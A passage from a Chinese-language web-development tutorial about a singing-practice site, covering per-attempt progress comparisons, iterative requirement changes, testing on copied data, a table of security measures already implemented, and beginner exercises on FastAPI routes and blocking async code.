"同一首歌"本身怎么认（`song_key()`）也有讲究：谱库里的歌、识谱识出来的歌、程序自带的谱子，来源不同，但都用"曲名去掉标点括号 + 声部"算出同一个编号。一开始只认谱库编号，结果首页选自带的《快嘴练习》和识谱来的练习曲一认成了两首——测试时才发现。

### ⑥ 第 k 次的对比：写一次，不再改

```python
def progress_review(jid, score, log):
    job = read_job(jid)
    p = os.path.join(JOBS, jid, "progress.json")
    members = [(x, j) for x, j in group_members(jid, job) if x == jid or j.get("created", 0) < job.get("created", 0)]
    rows = attempt_rows(members, force=jid)
    …
    summary.write_progress(p, …)                             # 本机大模型写：这一次和前面每一次比
```

只拿**这一次和它之前的**（`created` 更早的），所以第 2 次的对比永远只和第 1 次比；以后交了第 3 次，第 2 次的文件不动（测试里用 md5 确认过）。页面上，第 k 次标题下面有两个标签（`view_tabs()`），第 1 次没有；"和以前比"那一页（`compare_view()`）最上面列出之前每一次的链接，新窗口打开。

### ⑦ 改了一处，想想会影响哪里

同一组里每一次用同一份谱子。如果在其中一次"改正谱子错误"，别的几次还是旧谱子，比较就不对了。所以 `job_save_score` 也改了：组里每一次一起改、一起重新分析。

### ⑧ 需求变了四次：代码怎么跟着变

这个功能一天里改了四版，每一版都上线、被用户看过、再改：

| 版本 | 做法 | 用户的意见 |
|---|---|---|
| 7.31 | 同一浏览器 + 同一曲名，**猜**哪两次是一对 | 换手机、曲名差一个字就配不上；看不出两页连着 |
| 7.33 | 结果页上**明确**再交一段，配成"一对"；重交会顶掉旧的 | 同一首歌练好几次怎么办？ |
| 7.34–7.35 | 改成"一组"，每次都留着；整首歌一份累积的对比 | 第一次不该有对比；对比应该每次各一份 |
| 7.36 | 第 k 次各有一份"和前 k−1 次比"，写好不改 | 定下来了 |

能这样快地改，靠的是前面说的几条：数据是"加东西"、不改旧结构；页面一部分一个函数（`add_card`、`view_tabs`、`compare_view`），换掉一个不碰别的；每次都用复制的数据测完再上线。**先做一个能用的最小版本给人看，比在脑子里想清楚所有情况更快接近对的设计。**

### ⑨ 测试：用复制的数据，测完清理

不拿别人的真实结果做实验。复制一个已有的结果当"底稿"，再用一个测试用的设备编号（cookie）走三次：

- 第 1 次（底稿）：没有标签，没有对比。
- 第 2 次（结果页交一段好的录音）：两个标签，对比只和第 1 次比。
- 第 3 次（又交了第 1 次那段录音，唱词）：对比和第 1、2 次比，认出"以前改好过、这一次又犯的"；第 2 次的对比文件没变。
- 首页"继续练习"显示"交过 3 次"。

测试时还踩到一个坑：底稿是用 root 复制的，网站进程（singing 用户）写不进去，加组失败。日志里的 `Permission denied` 一眼就看出来——这就是为什么每一步都往 `log.txt` 里写话。测完把测试结果、组文件、测试设备的历史记录都删掉。

### 加一个功能的清单

1. 数据存在哪？能不能只"加几项"而不改已有结构？
2. 页面上怎么触发？（表单 / 按钮 / JavaScript 的 `fetch`）
3. 路由：方法、路径、参数；每个参数先按白名单检查。
4. 慢的事交给后台，路由马上返回（303 或 JSON）。
5. 哪些步骤必须成功、哪些可以失败？可以失败的单独 `try`，写日志。
6. 这个改动还会影响哪些已有功能？
7. 用复制的数据测，测完清理；写进开发过程记录。
8. 先上线一个最小版本给用的人看，再按意见改。

## 十三、安全清单（这个网站已经做的）

| 风险 | 做法 | 在哪 |
|---|---|---|
| 路径穿越 | 编号、文件名先 `re.fullmatch` 白名单 | `job_dir`、`job_file`、`job_demo` |
| 猜编号看别人的结果 | 32 位随机编号 | `uuid.uuid4().hex` |
| 超大文件 | nginx 45 MB；Python 边读边数 40 MB | `client_max_body_size`、`save_upload` |
| 刷上传 | nginx 每 IP 每分钟 20 次；排队超过 60 个拒收 | `limit_req`、`QUEUE_MAX` |
| 刷识谱（大模型很贵） | 每天最多 300 次；同一个谱子文件识过就用缓存 | `take_ocr_quota`、`library.cache_get` |
| 硬盘被塞满 | 剩不到 20 GB 就停止接收 | `MIN_FREE_GB` |
| 命令注入 | `subprocess.run` 一律用列表，不用 `shell=True` | 到处 |
| XSS | 用户文字一律 `html.escape`；放进 `<script>` 的用 `js_data` | 到处 |
| cookie 被偷 / 冒充提交 | `httponly`、`samesite="lax"` | `ensure_sid` |
| 密钥泄露 | 密钥放服务器上的文件里（`/etc/singing/ocr.key`），不进代码、不进仓库 | `ocr_key()` |
| 程序被攻破后的破坏范围 | 普通用户运行、只能写数据目录、只听本机端口 | `singing-web.service` |
| 不相信前端 | 编辑器发来的谱子在服务器上重新检查 | `score_edit.clean` |

还没做的：https（要域名和证书）。在那之前，录音和 cookie 在网络上是明文传的。

## 十四、练习

1. **读懂一个路由**。打开 `app.py`，找到 `job_audio`。回答：它为什么要先看 `has_accomp`？返回的是哪个文件？如果结果文件夹里三个文件都没有会怎样？
2. **找报错的出处**。故意上传一张图片当录音，看到什么提示？在 `app.py` 里找到说这句话的那一行。
3. **改一个上限**。在本机运行时（`本地运行.ps1`），把 `MAX_MB = 40` 改成 `1`，上传一段 2 MB 的录音，看到哪句话？为什么不是 nginx 挡的？（提示：本机运行时前面有没有 nginx？）改回来。
4. **加一个接口**。在 `app.py` 里加：

   ```python
   @app.get("/job/{jid}/info")
   def job_info(jid: str):
       job = read_job(jid)
       return {"status": job.get("status"), "kind": kind_of(job), "song": song_name(job), "group": job.get("group")}
   ```

   本机运行（`本地运行.ps1` 用的是 8090 端口），打开 `http://127.0.0.1:8090/job/<某个编号>/info` 看 JSON。然后想一想：`read_job` 里已经调用了 `job_dir`，所以这里不用再检查 `jid`——去 `read_job` 里确认这一点。最后问自己：这个接口返回的东西里，有没有不该让拿着链接的人看到的？（`owner` 就不该返回——它等于那个人"我的历史"的钥匙。）
5. **体会 `async def` 的危险**。在本机的 `hello.py` 里加：

   ```python
   import time

   @app.get("/slow")
   async def slow():
       time.sleep(10)
       return {"ok": True}
   ```

   开两个浏览器标签，一个打开 `/slow`，马上在另一个打开 `/`。`/` 要等多久？把 `async def slow` 改成 `def slow` 再试一次。

下一讲：前端——HTML、CSS 和一点 JavaScript：`page()` 拼出来的页面在浏览器里是怎么变成你看到的样子的，F12 怎么用。
